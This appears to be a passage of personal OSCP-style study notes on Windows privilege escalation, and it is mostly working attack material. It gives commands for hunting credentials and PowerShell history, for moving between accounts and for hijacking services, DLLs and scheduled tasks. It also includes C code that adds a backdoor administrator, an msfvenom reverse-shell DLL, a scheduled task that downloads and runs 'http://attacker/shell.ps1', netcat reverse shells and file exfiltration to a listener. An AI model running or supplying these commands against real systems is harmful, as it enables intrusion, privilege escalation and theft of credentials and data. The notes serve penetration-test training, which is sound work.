| System 🔥 | the strongest         |
| High      | Admin            |
| Medium    | Normal user      |
| Low       | sandbox (browser) |
| Untrusted | very limited       |
#### 7.14.1.6 UAC (User Account Control)
Standard Token
Admin Token
	Admin works Medium Integrity as default
	to be High => UAC Bypass


### 7.14.2 Situational Awareness
```powershell
whoami
```
**groups**
```powershell
whoami /groups
```
**POWERSHELL COMMANDS!**
**version**
```powershell
$PSVersionTable
```

```powershell
net user
```
```powershell
net localgroup
```
```powershell
net localgroup administrators
```
**users list**
```powershell
Get-LocalUser
```
**groups list**
```powershell
Get-LocalGroup
```
	Get-LocalGroup | Select Name
	Get-LocalGroup | Format-List *
**users of specific groups**
```powershell
Get-LocalGroupMember groupname
```
	Get-LocalGroupMember -Group "Device Owners"
	Get-LocalGroupMember -SID S-1-5-32-585
**system information**
```powershell
systeminfo
```
**NETWORKS INFORMATION**
**interfaces**
```powershell
ipconfig /all
```
**route table**
```powershell
route print
```
**active connections**
```powershell
netstat -ano
```

| Parameter | Application               |
| ------- | -------------------- |
| -a      | All TCP/UDP connections |
| -n      | No name resolution |
| -o      | Display PID            |
**32-bit programs**
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
```
**64-bit programs**
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
```
**active process**
```powershell
Get-Process
```

### 7.14.3 Hidden in Plain View

```powershell
Get-ChildItem -Path <path> -Include <extension> -File -Recurse -ErrorAction SilentlyContinue
```

```powershell
Get-ChildItem C:\Users\enterpriseuser -Recurse -File -ErrorAction SilentlyContinue | Select FullName
```
```powershell
Get-ChildItem C:\Users\enterpriseuser -Recurse -File -ErrorAction SilentlyContinue
```
```cmd
dir C:\Users\diana /s /b
```

| Parameter                         | Application                                  |
| ------------------------------- | --------------------------------------- |
| `-Path`                         | search path                              |
| `-Include`                      | File extension filter                        |
| `-File`                         | Only files, not folders                       |
| `-Recurse`                      | Search in subfolders                     |
| `-ErrorAction SilentlyContinue` | Ignore permission denied errors |

 ---
The best recipe (read all at once)

```powershell
Get-ChildItem C:\Users\diana\Documents -Filter *.txt | ForEach-Object { Get-Content $_ }
```
If you want the file name to be clear (very important)

```powershell
Get-ChildItem C:\Users\diana\Documents -Filter *.txt | ForEach-Object { Write-Host "===== $($_.Name) ====="; Get-Content $_.FullName }
```

If you are only looking for something important (like a password).

```powershell
Get-ChildItem C:\Users\diana\Documents -Filter *.txt | Select-String -Pattern "pass","password","admin","user"
```

Cooler version (OSCP style)
```powershell
Get-ChildItem C:\Users\diana -Recurse -File | Select-String -Pattern "password","pass","admin","credential"
```
```powershell
Get-ChildItem C:\Users\jeffadmin -Recurse -File -Include *.txt,*.xml,*.config,*.ps1,*.bat,*.ini | Select-String -Pattern "password|pass|admin|credential"
```
---
**keepass**
```powershell
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
```
```cmd
dir C:\ /s /b *.kdbx 2>nul
```
**other pass manager formats**
```powershell
Get-ChildItem -Path C:\ -Include *.kdbx,*.1pux,*.lpdb -File -Recurse -ErrorAction SilentlyContinue
```
```cmd
dir C:\ /s /b *.kdbx *.1pux *.lpdb 2>nul
```
---
---
**seraching apps files (example: xampp & inetpub)**
```powershell
Get-ChildItem -Path C:\xampp -Include *.txt,*.ini -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\inetpub -Include *.config,*.xml -File -Recurse -ErrorAction SilentlyContinue
```
```cmd
dir C:\xampp /s /b *.txt *.ini 2>nul
dir C:\inetpub /s /b *.config *.xml 2>nul
```
---
---
**searching home directory**
```powershell
Get-ChildItem -Path C:\Users\diana\ -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue
```
```cmd
dir C:\Users\diana\ /s /b *.txt *.pdf *.xls *.xlsx *.doc *.docx 2>nul
```
**seraching all users**
```powershell
Get-ChildItem -Path C:\Users\ -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue
```
```cmd
dir C:\Users\ /s /b *.txt *.pdf *.xls *.xlsx *.doc *.docx 2>nul
```
**searching all users Desktop**
```powershell
Get-ChildItem -Path C:\Users\*\Desktop\ -Recurse -ErrorAction SilentlyContinue
```
```cmd
dir C:\Users\*\Desktop\ /s /b 2>nul
```
**Public folders**
```powershell
Get-ChildItem -Path C:\Public -Recurse -ErrorAction SilentlyContinue
```
```cmd
dir C:\Public /s /b 2>nul
```
---
---

**group check for user**
```powershell
net user <USER>
```

**Writable directories**
```cmd
icacls C:\ /T /C | findstr "(W)"
```
```powershell
Get-ChildItem C:\ -Recurse -Directory -ErrorAction SilentlyContinue | ? { (Get-Acl $_.FullName).AccessToString -match "Write" }
```
```powershell
Get-ChildItem C:\ -Recurse -Directory -ErrorAction SilentlyContinue | ? { (Get-Acl $_.FullName).AccessToString -match "Write" }
```

**ACCESS TO ANOTHER USER**
```
Do I have GUI access?
    ↓ Yes → Runas
    ↓ No
        ↓ Member of Remote Management Users? → WinRM / Evil-WinRM
        ↓ Member of Remote Desktop Users? → RDP
        ↓ None?
            ↓ Is the session active? → PsExec
            ↓ doesn't have any session? → Scheduled Task
```
**GUI**
```powershell
runas /user:backupadmin cmd
```
**NO GUI**
from outside of windows
```bash
evil-winrm -i 10.10.10.10 -u USERNAME -p 'PASSWORD'
```
from inside of windows
```powershell
$cred = New-Object System.Management.Automation.PSCredential('USERNAME', (ConvertTo-SecureString 'PASSWORD' -AsPlainText -Force))
Enter-PSSession -ComputerName 127.0.0.1 -Credential $cred
```
	127.0.0.1:
	hostname
	$env:COMPUTERNAME

	CONDITION:
	net user backupadmin | findstr /i "remote"
	Get-LocalGroupMember "Remote Management Users"
**RDP**
Remote Desktop Users |  Administrators
```bash
# from Kali
xfreerdp /u:backupadmin /p:'admin123admin123!' /v:10.10.10.10

# with pass-the-hash (no plaintext cipher)
xfreerdp /u:backupadmin /pth:NTLM_HASH /v:10.10.10.10
```
**Scheduled Task**
no RDP | no WinRM | just credential
```powershell
# Creating a task that runs a reverse shell as backupadmin
$action  = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-c "IEX(New-Object Net.WebClient).DownloadString(''http://attacker/shell.ps1'')"'
$trigger = New-ScheduledTaskTrigger -Once -At (Get-Date).AddSeconds(5)
$cred    = New-ScheduledTaskPrincipal -UserId 'backupadmin' -LogonType Password -RunLevel Highest

Register-ScheduledTask -TaskName 'update' -Action $action -Trigger $trigger -Principal $cred
Start-ScheduledTask -TaskName 'update'

# Delete after execution
Unregister-ScheduledTask -TaskName 'update' -Confirm:$false
```
**schtasks**
```cmd
schtasks /create /tn "update" /tr "cmd /c whoami > C:\out.txt" /sc once /st 00:00 /ru USERNAME /rp PASSWORD
schtasks /run /tn "update"
type C:\out.txt
schtasks /delete /tn "update" /f
```
**PsExec**
```cmd
# Find the session ID of the target user
query session

# Execution inside the session of that user (requires SYSTEM)
PsExec.exe -s \\localhost -i <SESSION_ID> cmd
```

Equivalent to Sysinternals from Kali
```bash
impacket-psexec USERNAME:'PASSWORD'@10.10.10.10
```

```
# Equivalent to Sysinternals from Kali
impacket-psexec backupadmin:'admin123admin123!'@10.10.10.10
```

### 7.14.4 Information Goldmine PowerShell

```powershell
# 1. Current session history
Get-History

# 2. PSReadline history (the most important)
type (Get-PSReadlineOption).HistorySavePath

# 3. All users
foreach ($user in (Get-LocalUser | Where Enabled -eq $true)) {
    $path = "C:\Users\$($user.Name)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    if (Test-Path $path) { Write-Host "=== $($user.Name) ==="; type $path }
}

# 4. transcript files
Get-ChildItem -Path C:\ -Include *transcript* -File -Recurse -ErrorAction SilentlyContinue

# 5. Script Block Logging events
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -ErrorAction SilentlyContinue | Where-Object {$_.Id -eq 4104}
```
```
PSReadline History → Transcript file address
        ↓
Transcript file → The plaintext password for daveadmin
        ↓
Evil-WinRM → Access to daveadmin (Local Admin)
```
---
---
**history session**
```powershell
Get-History
```
	Clear-History
**PSReadline History**
```powershell
# Find the path of the history file
(Get-PSReadlineOption).HistorySavePath
```
```powershell
# Default path
type C:\Users\<username>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```
**default path**
C:\Users\<user>\Documents\ ← home directory of the user
C:\Users\Public\Transcripts\ → Central for all users
\\server\share\transcripts\ ← network share

**searching transcript files**
```powershell
Get-ChildItem -Path C:\Users\ -Include *transcript* -File -Recurse -ErrorAction SilentlyContinue
```
```powershell
Get-ChildItem -Path C:\ -Include *transcript* -File -Recurse -ErrorAction SilentlyContinue
```

**changing user via WinRM**
```powershell
$password = ConvertTo-SecureString "PASSWORD" -AsPlainText -Force
```
```powershell
$cred = New-Object System.Management.Automation.PSCredential("USERNAME", $password)
```
```powershell
Enter-PSSession -ComputerName WS01 -Credential $cred
```
	hostname
	$env:COMPUTERNAME
**changing user via Evil-WinRM**
```bash
# Sign! It must be escaped
evil-winrm -i 10.10.10.10 -u daveadmin -p "qwertqwertqwert123\!\!"
```

**PowerShell Script Block Logging**
```powershell
# Check for activation
Get-ItemProperty HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging

# Reading from the Event Log
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" | Where-Object {$_.Id -eq 4104} | Select-Object -ExpandProperty Message
```

### 7.14.5 Automated Enumeration

**sending Scanner**
```bash
cp /usr/share/peass/winpeas/winPEASx64.exe .
```
```bash
python3 -m http.server 80
```

```bash
nc 10.10.10.10 4444
```
```powershell
powershell
```
**winPEAS**
```powershell
iwr -uri http://10.10.10.10/winPEASx64.exe -Outfile winPEAS.exe
```
```powershell
.\winPEAS.exe
```
**Seatbelt**
```powershell
iwr -uri http://10.10.10.10/Seatbelt.exe -Outfile Seatbelt.exe
```

```powershell
# All checks (winPEAS equivalent)
.\Seatbelt.exe -group=all

# Only user related checks
.\Seatbelt.exe -group=user

# System related checks only
.\Seatbelt.exe -group=system

# More sensitive checks (requires higher access)
.\Seatbelt.exe -group=misc
```
```powershell
# PowerShell history and transcript
.\Seatbelt.exe PowerShell

# Stored credentials
.\Seatbelt.exe WindowsCredentialFiles
.\Seatbelt.exe CredEnum

# scheduled tasks
.\Seatbelt.exe ScheduledTasks

# Vulnerable services
.\Seatbelt.exe Services

# Information network
.\Seatbelt.exe NetworkShares
.\Seatbelt.exe NetworkConnections

# Installed programs
.\Seatbelt.exe InstalledProducts

# UAC settings
.\Seatbelt.exe UAC

# Important registry keys
.\Seatbelt.exe RegistryAutoRuns

# Files containing passwords
.\Seatbelt.exe InterestingFiles
```

```powershell
# Step 1: Load the script into memory
. .\PrivescCheck.ps1

# Second step: Run the main scan function
Invoke-PrivescCheck
```

```powershell
# Step 1: Load the script into memory
. .\PowerUp.ps1

# Step 2: Run a scan for all Elevation Vulnerabilities
Invoke-AllChecks
```

**JAWS**
from Github
```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.10/jaws-enum.ps1')
```
download and execute
```powershell
iwr -uri http://10.10.10.10/jaws-enum.ps1 -Outfile jaws.ps1
```
```powershell
.\jaws.ps1
```

| | WinPEAS | Seatbelt | JAWS |
|--|---------|----------|------|
| type | EXE | EXE | PowerShell |
| speed | average | quick | quick |
| Details | too much | average | average |
| AV detection | up | average | down |
| Need to upload | yes | yes | No (can run in-memory) |
| Color output | yes | no | no |
| Select category | no | yes | no |
```
AV not enabled?
    ↓ Yes → winPEAS (more info)

AV blocking?
    ↓
    Can you upload the EXE?
        ↓ Yes → Seatbelt (less detection)
        ↓ No → JAWS (PowerShell only, in-memory)

None of them worked?
    ↓ Manual enumeration with PowerShell commands

```


## 7.15 Leveraging Windows Services
### 7.15.1 Service Binary Hijacking

```
Get-CimInstance → Find non-System32 binaries
        ↓
icacls → Checking permission (following F for Users)
        ↓
Creating a malicious binary on Kali + cross-compile
        ↓
replacing the original binary
        ↓
restart the service (directly or through reboot)
        ↓
Verify with Get-LocalGroupMember administrators
```

```powershell
Get-WmiObject win32_service | Select-Object Name, DisplayName, PathName, StartUser | Where-Object {$_.StartUser -notlike "*LocalSystem*" -and $_.StartUser -notlike "*NetworkService*"}
```

**List of services**
```powershell
Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}
```
	binary which is not in       C:\Windows\System32
```cmd
wmic service get name,state,pathname
```
```cmd
wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /i /v """"
```
```powershell
wmic service where "pathname like '%EnterpriseService.exe%'" get name,displayname,pathname
```
**checking permissions**
```powershell
icacls "C:\xampp\apache\bin\httpd.exe"
```

```powershell
Get-Acl output.txt | Format-List
```

```powershell
Add-Content C:\Users\Administrator\dns.ps1 'YOUR_REVERSE_SHELL_CODE_HERE'
```
```powershell
powershell -ExecutionPolicy Bypass -File C:\Users\Administrator\dns.ps1
```

| 🔤 Mask | 💡 Simple meaning   | What can you do?        | 🎯 for hacking               |
| ------- | -------------- | ------------------------- | ------------------------ |
| **F**   | Full Access    | Remove ✔ change ✔ replace ✔   | 🔴 Excellent (direct exploit) |
| **M**   | Modify         | Delete ✔ Change ✔ Create File ✔ | 🔴 very good              |
| **RX**  | Read + Execute | Run and read only       | ❌ lock (requires exploit)  |
| **R**   | Read Only      | Read only                | ❌ Useless               |
| **W**   | Write          | write only (limited)         | It depends            |
| **I**   | Inherited      | It came from the folder above       | ⚪ Just an explanation            |

| Mask | Meaning                                        |
| ---- | ------------------------------------------- |
| F    | Full Access — the file can be replaced |
| M    | Modify                                      |
| RX   | Read + Execute — cannot be replaced ❌     |
| R    | Read Only                                   |
| W    | Write Only                                  |
| I    | inherited                                   |
**adduser.c** #adduser
```C
#include <stdlib.h>

int main()
{
  int i;
  i = system("net user dave2 password123! /add");
  i = system("net localgroup administrators dave2 /add");
  return 0;
}
```
**compile**
```bash
x86_64-w64-mingw32-gcc adduser.c -o adduser.exe
```

**sending**
```bash
python3 -m http.server 80
```
**download on target**
```powershell
iwr -uri http://10.10.10.10/adduser.exe -OutFile adduser.exe
```
**move**
```powershell
move C:\xampp\mysql\bin\mysqld.exe mysqld.exe
```
```powershell
move .\adduser.exe C:\xampp\mysql\bin\mysqld.exe
```

**execute binary**
with permission:
```cmd
net stop mysql
net start mysql
```
without permission:
```powershell
Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'mysql'}
```
	Name  StartMode
	----  -------
	mysql Auto
**Checking for reboot privileges**
```powershell
whoami /priv
```
**Rebooting**
```powershell
shutdown /r /t 0
```
**confirm adduser.c**
```powershell
Get-LocalGroupMember administrators
```

---
---
**AUTOMATION**
**Import PowerUp.ps1 and execute Get-ModifiableServiceFile**
```bash
cp /usr/share/windows-resources/powersploit/Privesc/PowerUp.ps1 .
```
```bash
python3 -m http.server 80
```
```powershell
iwr -uri http://10.10.10.10/PowerUp.ps1 -Outfile PowerUp.ps1
```
```powershell
powershell -ep bypass
```
```powershell
. .\PowerUp.ps1
```
```powershell
Get-ModifiableServiceFile
```
**AbuseFunction**
```powershell
Install-ServiceBinary -Name 'mysql'
```

```powershell
$ModifiableFiles = echo 'C:\xampp\mysql\bin\mysqld.exe' | Get-ModifiablePath -Literal
```
```powershell
$ModifiableFiles
```
```powershell
$ModifiableFiles = echo 'C:\xampp\mysql\bin\mysqld.exe argument' | Get-ModifiablePath -Literal
```
```powershell
$ModifiableFiles
```
```powershell
$ModifiableFiles = echo 'C:\xampp\mysql\bin\mysqld.exe argument -conf=C:\test\path' | Get-ModifiablePath -Literal
```
```powershell
$ModifiableFiles
```

### 7.15.2 DLL Hijacking



```
Check the installed programs
        ↓
FileZilla 3.63.1 → Vulnerable to DLL hijacking
        ↓
Process Monitor → TextShaping.dll is missing in the FileZilla folder
        ↓
Checking the write permission on the folder → We have
        ↓
Create a malicious DLL and place it in the FileZilla folder
        ↓
Wait for the admin to open the program
        ↓
dave3 in Administrators ✅
```


**Standard DLL search order**
1. The directory from which the application loaded.
2. The system directory.
3. The 16-bit system directory.
4. The Windows directory.
5. The current directory.
6. The directories that are listed in the PATH environment variable.

**make dll file**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.10 LPORT=1234 -e x64/xor_dynamic -i 5 -f dll -o EnterpriseServiceOptional.dll
```
**list of services**
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
```
for example:
	FileZilla 3.63.1 DLL hijacking
			=>
			Exploit Database
			GitHub
			Google
**checking permission**
```powershell
echo "test" > 'C:\FileZilla\FileZilla FTP Client\test.txt'
```
```powershell
type 'C:\FileZilla\FileZilla FTP Client\test.txt'
```
**Process Monitor**
	C:\tools\Procmon\
		Procmon64.exe
Process Name → is → filezilla.exe → Include
Operation → is → CreateFile → Include
Path → contains → TextShaping.dll → Include

In a real penetration test, we don't have admin access on the target system — so we can't run Process Monitor there.
```
target system
    ↓
Copy the program binary (eg filezilla.exe and its files)
    ↓
On your own system (Kali or personal Windows VM)
    ↓
Install the same program
    ↓
Run Process Monitor with admin (because it's your system)
    ↓
See which DLLs are loaded and which are missing
    ↓
Go back with this information and hit the exploit target
```

**start service**
```powershell
wmic service where "pathname like '%EnterpriseService.exe%'" get name,displayname,pathname
```
```powershell
Get-Service EnterpriseService
Start-Service EnterpriseService
Restart-Service EnterpriseService
```
#### 7.15.2.1 COPYING
**RDP**
```powershell
# On the target, copy the file to an accessible folder
copy "C:\FileZilla\FileZilla FTP Client\filezilla.exe" C:\Users\Public\filezilla.exe
```
Then download directly through RDP file transfer.
**SMB**
```bash
# Start an SMB server on Kali
impacket-smbserver share . -smb2support
```
```powershell
# Copy the target file to Kali
copy "C:\FileZilla\FileZilla FTP Client\filezilla.exe" \\10.10.10.10\share\filezilla.exe
```
ERROR:
```bash
impacket-smbserver share . -smb2support -username test -password 1234
```
```powershell
net use \\10.10.10.10\share /user:test 1234
```
```powershell
copy "C:\Services\EnterpriseService.exe" \\10.10.10.10\share\
```

**Web**
```bash
python3 -m uploadserver 80
```
```powershell
# Upload to target
$file = "C:\FileZilla\FileZilla FTP Client\filezilla.exe"
Invoke-RestMethod -Uri "http://10.10.10.10/upload" -Method Post -InFile $file
```
**Netcat**
```bash
# Be ready to receive on Kali
nc -lvnp 4445 > filezilla.exe
```
```powershell
cmd /c "nc.exe 10.10.10.10 4445 < C:\FileZilla\FileZilla FTP Client\filezilla.exe"
```

**basic DLL**
```C++
BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
        case DLL_PROCESS_ATTACH:  // When the program loads the DLL
        break;
        case DLL_THREAD_ATTACH:
        break;
        case DLL_THREAD_DETACH:
        break;
        case DLL_PROCESS_DETACH:  // When the program unloads the DLL
        break;
    }
    return TRUE;
}
```
**poisoned C++ DLL**
```C++
#include <stdlib.h>
#include <windows.h>

BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
        case DLL_PROCESS_ATTACH:
        int i;
        i = system("net user dave3 password123! /add");
        i = system("net localgroup administrators dave3 /add");
        break;
        case DLL_THREAD_ATTACH:
        break;
        case DLL_THREAD_DETACH:
        break;
        case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```
**compile**
```bash
x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll
```
**sending**
```bash
python3 -m http.server 80
```
```powershell
iwr -uri http://10.10.10.10/TextShaping.dll -OutFile 'C:\FileZilla\FileZilla FTP Client\TextShaping.dll'
```
	waiting for admin to execute the service...
**checking the result**
```powershell
net user
```
```powershell
net localgroup administrators
```

| | Binary Hijacking | DLL Hijacking |
|--|-----------------|---------------|
| What is replaced? | The entire service binary | A DLL |
| condition | write on binary | write on the DLL folder |
| trigger | restart the service | Open the app |
| result privilege | Service privilege | privilege The person who opened the program |

### 7.15.3 Unquoted Service Paths

| | Binary Hijacking | DLL Hijacking | Unquoted Path |
|--|-----------------|---------------|---------------|
| The main condition | Write on binary | Write on the DLL folder | Write on one of the interpretation paths + path without quote |
| What is replaced? | The entire binary | A DLL | A new binary in the wrong path |
| PowerUp tool | `Get-ModifiableServiceFile` | — | `Get-UnquotedService` |
| AbuseFunction | `Install-ServiceBinary` | — | `Write-ServiceBinary` |

```
wmic service get name,pathname | findstr ...
        ↓
GammaService → path without quotes and with spaces
        ↓
List the interpretive paths
        ↓
icacls on each route → Find out where you have Write
        ↓
Put the malicious binary with the correct name in that path
        ↓
Restart the service (or reboot if you can't)
        ↓
dave2 in Administrators ✅
```

---
---


C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe
=>
C:\Program.exe → First
C:\Program Files\Enterprise.exe → Second
C:\Program Files\Enterprise Apps\Current.exe → third ✅ (here we have write)
C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe → Fourth (Main)

**List of services**
```powershell
Get-CimInstance -ClassName win32_service | Select Name,State,PathName
```
**List of services with spaces and missing quotes (BETTER)**
```cmd
wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """
```

**checking permissions**
```powershell
icacls "C:\"
icacls "C:\Program Files"
icacls "C:\Program Files\Enterprise Apps"
```
BUILTIN\Users:(OI)(CI)(RX,W) ← W means Write ✅

| Symbol | Meaning                                                      |
| ---- | --------------------------------------------------------- |
| F    | Full Access                                               |
| M    | Modify                                                    |
| RX   | Read + Execute                                            |
| W    | Write                                                     |
| (OI) | Object Inherit — Subfiles also have this permission    |
| (CI) | Container Inherit — Subfolders also have this permission |
| (I)  | Inherited — inherited from a higher folder                   |
**restart checking**
```powershell
Start-Service SERVICENAME
Stop-Service SERVICENAME
```

**adduser.exe** #adduser
```bash
python3 -m http.server 80
```
```powershell
iwr -uri http://10.10.10.10/adduser.exe -Outfile Current.exe
```
```powershell
copy .\Current.exe 'C:\Program Files\Enterprise Apps\Current.exe'
```
	C:\Program.exe
	C:\Program Files\Enterprise.exe
	C:\Program Files\Enterprise Apps\Current.exe
	C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe
```powershell
Start-Service SERVICENAME
# It might give an error — never mind, our binary is executed
```
**confirm**
```powershell
net user                        # dave2 should be
net localgroup administrators   # dave2 should be
```

**AUTOMATION**
```powershell
iwr http://10.10.10.10/PowerUp.ps1 -Outfile PowerUp.ps1
```
ignoring Execution Policy
```powershell
powershell -ep bypass
```
```powershell
. .\PowerUp.ps1
```
```powershell
Get-UnquotedService
```
masking payload
```powershell
Write-ServiceBinary -Name 'SERVICENAME' -Path "C:\Program Files\Enterprise Apps\Current.exe"
```
	SERVICENAME
	C:\Program Files\Enterprise Apps\Current.exe
```powershell
Restart-Service GammaService
```
**confirm**
```powershell
net user
```
```powershell
net localgroup administrators
```



### 7.15.4 Scheduled Tasks


| | Service Binary Hijacking | Scheduled Task |
|--|------------------------|----------------|
| What is replaced? | Service binary | binary specified in action |
| execution trigger | Restart the service or reboot | specific time or event |
| Need to restart | yes | No — it runs itself |
| to find | `Get-CimInstance` | `schtasks /query` |

```
schtasks /query /fo LIST /v
        ↓
Find a Task that:
  - Run As User = admin or SYSTEM
  - Next Run Time is in the future
  - Its binary can be replaced
        ↓
icacls on binary → Check Write permission
        ↓
Replace with adduser.exe
        ↓
Wait for the Task to run automatically
        ↓
dave2 in Administrators ✅
```


```
1. What user does Task run as?
    → If it's SYSTEM or admin, it's worth checking

2. When is the trigger?
    → If it was in the past and will not be repeated, it is useless
    → If it's every few minutes or every day, that's great

3. What program is running?
    → Can we replace that binary?
```
**enumerate the Scheduled Tasks**
```powershell
Get-ScheduledTask
```
```powershell
Get-ScheduledTask | Format-List *
```
```cmd
schtasks /query /fo LIST /v
```
Author → Who created the task?
Task To Run → What binary is executed
Run As User → What user privilege does it run with?
Next Run Time → Will it run again?
Last Run Time → When was the last time it was run
	EXAMPLE:
	TaskName    : \Microsoft\CacheCleanup
	Task To Run : C:\Users\user\Pictures\BackendCacheCleanup.exe
Run As User: daveadmin → Runs with admin privilege!
Schedule: Repeats every minute → regularly!
	Author      : daveadmin
**checking the permission**
```powrshell
icacls C:\Users\user\Pictures\BackendCacheCleanup.exe
```
**replacing the binary**

```bash
# On Kali
python3 -m http.server 80
```
```powershell
# on target
iwr -Uri http://10.10.10.10/adduser.exe -Outfile BackendCacheCleanup.exe

# Backup of the original file
move .\Pictures\BackendCacheCleanup.exe BackendCacheCleanup.exe.bak

# to replace
move .\BackendCacheCleanup.exe .\Pictures\
```
**confirm**
```powershell
net user # dave2 should be
net localgroup administrators # dave2 should be
```

```powershell
# Wait a minute, then check
net user                       # dave2 should be
net localgroup administrators  # dave2 should be
```

---
```powershell
mkdir C:\freezeScript

$cmd = 'net user hacker Pass123! /add; net localgroup administrators hacker /add'

$cmd | Out-File -FilePath C:\freezeScript\win2016.ps1 -Encoding ASCII
```

## 7.16 Using Exploits
3 types of exploits for Privilege Escalation:
1. Application-based vulnerabilities
→ Installed programs with high privilege + vulnerability = RCE with high privilege

2. Windows Kernel exploits
→ Vulnerability in Windows kernel → Direct to SYSTEM

3. Abuse Windows Privileges
→ The user has a special privilege (such as SeImpersonatePrivilege) → It can be abused

### 7.16.1 Kernel Exploit
**checking privilages**
```powershell
whoami /priv
```
**checking system**
```powershell
systeminfo
```
**checking security patches**
```powershell
Get-CimInstance -Class win32_quickfixengineering | Where-Object { $_.Description -eq "Security Update" }
```
**serching for exploit**
- exploit-db.com
- github.com
- MSRC (Microsoft Security Response Center)

	Windows 11 22h2

**execute**
```powershell
.\CVE-2023-29360.exe
```
**confirm**
```powershell
whoami
```

### 7.16.2 SeImpersonatePrivilege

**GodPotato:**
.net version:
```powershell
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP' -Recurse | Get-ItemProperty -Name Version,Release -ErrorAction SilentlyContinue | Select-Object Version, Release

ls C:\Windows\Microsoft.NET\Framework

[Environment]::Version

reg query "HKLM\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full" /v Release

$PSVersionTable.CLRVersion
```
```powershell
.\GodPotato-NET4.exe -cmd "whoami"
```
```powershell
.\GodPotato-NET4.exe -cmd "net user hacker Password123 /add"
.\GodPotato-NET4.exe -cmd "net localgroup administrators hacker /add"
```
```bash
nc -lnvp 4444
```
```powershell
.\GodPotato-NET4.exe -cmd "nc.exe -e cmd.exe <IP_KALI> <PORT>"
```

**SigmaPotato:**
**checking**
```powershell
whoami /priv
```

A Named Pipe Server (us) → creates a pipe
        ↓
A process with high privilege (SYSTEM) is connected to the pipe
        ↓
With SeImpersonatePrivilege, we can steal its token
        ↓
We perform operations with SYSTEM privilege
**download tool**
```bash
wget https://github.com/tylerdotrar/SigmaPotato/releases/download/v1.2.6/SigmaPotato.exe
```
```bash
python3 -m http.server 80
```

**directory permission**
```powershell
New-Item test.txt -ItemType File
```
```cmd
echo test > test.txt
```

```powershell
iwr -uri http://10.10.10.10/SigmaPotato.exe -OutFile SigmaPotato.exe
```
```cmd
curl -o SigmaPotato.exe http://10.10.10.10/SigmaPotato.exe
```
**execute**
add user
```powershell
.\SigmaPotato.exe "net user dave4 lab /add"
```
**confirm**
```powershell
net user
```
**execute**

add user to Administrators group
```powershell
.\SigmaPotato.exe "net localgroup Administrators dave4 /add"
```
**confrim**
```powershell
net localgroup Administrators
```

All of these exploit SeImpersonatePrivilege, but in slightly different ways:

| Tools        | Explanation                          |
| ------------ | ------------------------------ |
| SigmaPotato  | Newer, more stable               |
| GodPotato    | For newer Windows          |
| JuicyPotato  | Older, for older Windows |
| SweetPotato  | Combination of several methods                  |
| RottenPotato | First edition, old              |
Other privileges that can be abused
```
SeImpersonatePrivilege → SigmaPotato/GodPotato (we reviewed today)
SeBackupPrivilege → Read any file on the system
SeAssignPrimaryToken → Similar to SeImpersonate
SeLoadDriver → Loading malicious kernel driver
SeDebug → Access to any process including SYSTEM processes
```

```
Enumeration (17.1)
    ├── Situational Awareness
    ├── Hidden in Plain View (sensitive files)
    ├── PowerShell History & Transcription
    └── winPEAS / Seatbelt / JAWS

Windows Services (17.2)
    ├── Service Binary Hijacking
    ├── DLL Hijacking
    └── Unquoted Service Paths

Other Components (17.3)
    ├── Scheduled Tasks
    ├── Kernel Exploits (CVE-2023-29360)
    └── SeImpersonatePrivilege (SigmaPotato)
```



## 7.17 Windows Privilege Escalation

 🛡️ PrivescCheck.ps1 + PowerUp.ps1 + Seatbelt.exe Cheat Sheet — OSCP Ready

This cheat sheet covers three key Windows Privilege Escalation tools with a focus on **quick output analysis**.

---



### 7.17.1 The "TL;DR" Strategy

| Tools | Quick order | Just look for this |
|-------|-----------|-----------------|
| **PrivescCheck** | `Invoke-PrivescCheck` | `Status: Vulnerable - Severity: High` |
| **PowerUp** | `Invoke-AllChecks` | `[*] Vulnerable` or `[!]` |
| **Seatbelt** | `-group=all` | `InterestingProcesses`, `TokenPrivileges` |
| **WinPEAS** | `winpeas.exe` | 🔴 Red-on-Yellow |

> 💡 **OSCP Golden Rule:** Whatever tool you run, **save** the output and then search only for key keywords with `grep` or `findstr`.

---

### 7.17.2 1. PrivescCheck.ps1 — by itm4n

The latest and greatest PowerShell tool for Windows PrivEsc. Its output is structured and parsable.

#### 7.17.2.1 Basic Execution

```powershell
# Basic checks (fastest)
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"

# Extended + Report (recommended for practical exam)
